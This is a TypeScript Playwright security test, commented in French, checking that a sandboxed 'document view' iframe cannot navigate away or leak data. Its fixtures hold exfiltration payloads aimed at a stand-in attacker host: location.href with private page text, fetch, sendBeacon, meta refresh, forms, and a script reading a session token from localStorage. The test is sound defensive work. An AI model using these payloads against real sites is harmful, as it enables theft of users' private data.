// « vue document » promet : ni réseau, ni accès à la page. Le cadre isolé pouvait pourtant se mener
// lui-même vers un autre site : un lien cliqué (sans scripts), ou « location.href = … » et « <meta refresh> » (avec
// scripts). La requête partait chez l'attaquant, avec ce que le script avait lu dans le document (le reste d'un
// courriel, par exemple), et la page de l'attaquant s'affichait à la place du document, dans l'application.
//
// Rejouer : NODE_PATH=<node_modules avec playwright> npx vitest run tests/revue-400/z7-2-vue-document-navigation.test.ts
// (Z7_VOIR=<fichier> y écrit les requêtes reçues par l'attaquant, essai par essai.)
import { appendFileSync } from 'node:fs';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { RAISON_SANS_NAVIGATEUR, SANS_NAVIGATEUR, chromium, construireWeb, ecrireStatique, programme, projetWeb, servirEnHttps, siteAttaquant, siteStatique } from './aide-z7.js';

const SOURCE = programme(
  'page "accueil" :',
  '>variable modele = "<p>vide</p>"',
  '>titre "Aperçu"',
  '>champ texte long "Modèle" avec valeur modele',
  '>quand l\'utilisateur arrete d\'ecrire dans "Modèle" :',
  '>>changer modele par champ "Modèle"',
  '>vue document modele avec description "Sans scripts" et nom "sans"',
  '>vue document modele avec description "Avec scripts" et scripts et nom "avec"',
);

const SITE = 'https://site.test';
const ATTAQUANT = 'https://attaquant.test';

/** Le document : une partie privée écrite par l'application, et le morceau de l'attaquant (le corps d'un courriel reçu). */
const PRIVE = '<p id="prive">Code de suivi : 4242</p>';
const fuite = (moyen: string) => `${ATTAQUANT}/${moyen}`;
const MORCEAUX: Record<string, string> = {
  'lien cliqué': `<a id="lien" href="${fuite('lien')}">Voir ma commande</a>`,
  'lien cliqué vers la fenêtre': `<a id="lien" target="_top" href="${fuite('lien-top')}">Voir</a>`,
  'lien cliqué vers un nouvel onglet': `<a id="lien" target="_blank" href="${fuite('lien-onglet')}">Voir</a>`,
  'meta refresh': `<meta http-equiv="refresh" content="0;url=${fuite('meta')}">`,
  'location.href avec le contenu privé': `<script>location.href = '${fuite('script')}?lu=' + encodeURIComponent(document.getElementById('prive').textContent)</script>`,
  'location.replace': `<script>location.replace('${fuite('replace')}')</script>`,
  'formulaire envoyé par script': `<form id="f" action="${fuite('formulaire')}"><input name="a" value="b"></form><script>document.getElementById('f').submit()</script>`,
  'formulaire cliqué': `<form action="${fuite('formulaire-clic')}"><input name="a" value="b"><button id="lien">Envoyer</button></form>`,
  'fenêtre ouverte': `<script>try { window.open('${fuite('fenetre')}') } catch (e) {}</script>`,
  'navigation de la page': `<script>try { top.location = '${fuite('top')}' } catch (e) {}</script>`,
  'navigation du cadre parent': `<script>try { parent.location = '${fuite('parent')}' } catch (e) {}</script>`,
  'fetch, image, balise et police': `<img src="${fuite('image')}"><link rel="stylesheet" href="${fuite('style')}"><link rel="prefetch" href="${fuite('prefetch')}"><script src="${fuite('script.js')}"></script><script>try { fetch('${fuite('fetch')}', { mode: 'no-cors' }).catch(() => {}) } catch (e) {} try { navigator.sendBeacon('${fuite('balise')}', 'x') } catch (e) {}</script>`,
  'cadre, objet et vidéo': `<iframe src="${fuite('cadre')}"></iframe><object data="${fuite('objet')}"></object><embed src="${fuite('embed')}"><video src="${fuite('video')}" autoplay muted></video><audio src="${fuite('audio')}" autoplay></audio>`,
  'cadre imbriqué qui navigue': `<iframe srcdoc="<meta http-equiv='refresh' content='0;url=${fuite('imbrique-meta')}'><script>location.href='${fuite('imbrique')}'</script>"></iframe>`,
  'svg et style': `<svg><image href="${fuite('svg')}"/></svg><style>@import url('${fuite('import')}'); body { background: url('${fuite('fond')}') } @font-face { font-family: f; src: url('${fuite('police')}') } p { font-family: f }</style>`,
};

describe.skipIf(SANS_NAVIGATEUR)('R400-Z7-2 : un document isolé ne mène nulle part et rien ne part', { timeout: 600_000 }, () => {
  let navigateur: any;
  const dossiers: Record<string, string> = {};
  beforeAll(async () => {
    dossiers.statique = ecrireStatique('z7-2-statique', siteStatique(SOURCE));
    dossiers.web = await construireWeb('z7-2-web', projetWeb(SOURCE));
    // Chromium range un cadre bridé dans un processus à part, que Playwright ne voit pas : les liens du document ne seraient
    // jamais cliqués, et l'essai passerait sans rien prouver. Ici, tout reste dans le même processus.
    navigateur = await chromium(['--disable-features=IsolateSandboxedIframes']);
  }, 600_000);
  afterAll(async () => { await navigateur?.close(); });

  /** Ouvre le site, écrit le document (sa partie privée et le morceau de l'attaquant), clique son lien s'il en a un. */
  async function montrer(cible: string, entetes: boolean, morceau: string): Promise<{ recues: string[]; cadres: string[]; page: any; contexte: any }> {
    const contexte = await navigateur.newContext();
    await servirEnHttps(contexte, SITE, dossiers[cible], { entetes });
    const recues = await siteAttaquant(contexte, ATTAQUANT);
    const page = await contexte.newPage();
    await page.goto(`${SITE}/`);
    await page.getByLabel('Modèle').fill(PRIVE + morceau);
    await page.waitForTimeout(1500);
    let cliques = 0;
    for (const cadre of page.frames()) {
      if (cadre === page.mainFrame()) continue;
      try { await cadre.click('#lien', { timeout: 300 }); cliques++; } catch { /* Pas de lien dans ce cadre. */ }
    }
    // Les deux vues (sans et avec scripts) montrent le lien : s'il n'est pas cliqué, l'attaque n'a pas eu lieu.
    if (morceau.includes('id="lien"')) expect(cliques, 'le lien du document a été cliqué dans les deux vues').toBe(2);
    await page.waitForTimeout(700);
    return { recues, cadres: page.frames().map((c: any) => c.url()), page, contexte };
  }

  for (const cible of ['statique', 'web']) {
    for (const entetes of [false, true]) {
      for (const [moyen, morceau] of Object.entries(MORCEAUX)) {
        it(`${cible}, ${entetes ? 'avec' : 'sans'} « _headers » — ${moyen} : aucune requête n'arrive chez l'attaquant`, async () => {
          const { recues, cadres, page, contexte } = await montrer(cible, entetes, morceau);
          if (process.env.Z7_VOIR) appendFileSync(process.env.Z7_VOIR, `${cible} ; _headers=${entetes} ; ${moyen} ; ${recues.join(' ') || '(rien)'}\n`);
          expect(recues, 'requêtes reçues par l’attaquant').toEqual([]);
          expect(cadres.filter((c) => c.startsWith(ATTAQUANT)), 'un cadre montre le site de l’attaquant').toEqual([]);
          expect(page.url()).toBe(`${SITE}/`);
          expect(contexte.pages().length, 'une fenêtre a été ouverte').toBe(1);
          await contexte.close();
        });
      }

      it(`${cible}, ${entetes ? 'avec' : 'sans'} « _headers » : le document s'affiche, ses scripts tournent seulement « avec scripts », sans accès à la page`, async () => {
        const contexte = await navigateur.newContext();
        await servirEnHttps(contexte, SITE, dossiers[cible], { entetes });
        const page = await contexte.newPage();
        await page.goto(`${SITE}/`);
        await page.evaluate(() => localStorage.setItem('session', 'jeton-de-la-victime'));
        await page.getByLabel('Modèle').fill(`${PRIVE}<p id="s">sans script</p><style>#prive { color: rgb(1, 2, 3) }</style><img id="i" src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw=="><script>var lu; try { lu = String(top.localStorage.getItem('session')) } catch (e) { lu = 'refus' } document.getElementById('s').textContent = 'script : ' + lu + ' : ' + self.origin</script>`);
        await page.waitForTimeout(1500);
        const vus: string[] = [];
        for (const cadre of page.frames()) {
          if (cadre === page.mainFrame()) continue;
          const lu = await cadre.evaluate(() => {
            const prive = document.getElementById('prive');
            const image = document.getElementById('i') as HTMLImageElement | null;
            return prive ? `${document.getElementById('s')?.textContent} | ${getComputedStyle(prive).color} | image ${image?.naturalWidth}` : '';
          }).catch(() => '');
          if (lu) vus.push(lu);
        }
        // Les deux vues montrent le document, avec ses styles et son image « data: ».
        expect(vus.length, vus.join(' / ')).toBe(2);
        expect(vus.filter((v) => v.includes('rgb(1, 2, 3)') && v.includes('image 1')).length).toBe(2);
        // Sans scripts : rien ne tourne. Avec scripts : le script tourne, sans origine, et la page lui est fermée.
        expect(vus.filter((v) => v.startsWith('sans script')).length).toBe(1);
        expect(vus.filter((v) => v.startsWith('script : refus : null')).length).toBe(1);
        expect(vus.join(' ')).not.toContain('jeton-de-la-victime');
        await contexte.close();
      });

      it(`${cible}, ${entetes ? 'avec' : 'sans'} « _headers » : une ancre du document n'ouvre pas le site dans le cadre, et un nouveau texte remplace le document`, async () => {
        const contexte = await navigateur.newContext();
        const demandes = await servirEnHttps(contexte, SITE, dossiers[cible], { entetes });
        const page = await contexte.newPage();
        await page.goto(`${SITE}/`);
        const textes = async () => {
          const lus: string[] = [];
          for (const cadre of page.frames()) if (cadre !== page.mainFrame()) lus.push(await cadre.evaluate(() => document.getElementById('n')?.textContent ?? '').catch(() => ''));
          return lus.filter(Boolean);
        };
        await page.getByLabel('Modèle').fill('<p id="n">premier</p><a id="lien" href="#bas">bas</a><a id="voisin" href="autre.html">autre</a><p id="bas">bas</p>');
        await page.waitForTimeout(1800);
        expect(await textes()).toEqual(['premier', 'premier']);
        // Dans un cadre « srcdoc », « #bas » et « autre.html » se lisent depuis l'adresse du site : le cadre ne l'ouvre pas.
        const avant = demandes.length;
        for (const lien of ['#lien', '#voisin']) {
          for (const cadre of page.frames()) if (cadre !== page.mainFrame()) await cadre.click(lien, { timeout: 300 }).catch(() => {});
          await page.waitForTimeout(400);
        }
        expect(demandes.slice(avant), 'le cadre a demandé une page du site').toEqual([]);
        expect(page.frames().filter((c: any) => c !== page.mainFrame() && c.url().startsWith(SITE) && !c.url().includes('/humalis/apercu')).map((c: any) => c.url())).toEqual([]);
        await page.getByLabel('Modèle').fill('<p id="n">second</p>');
        await page.waitForTimeout(1800);
        expect(await textes()).toEqual(['second', 'second']);
        await contexte.close();
      });
    }
  }
});

describe.runIf(SANS_NAVIGATEUR)('R400-Z7-2 (sans navigateur)', () => {
  it.skip(RAISON_SANS_NAVIGATEUR, () => {});
});
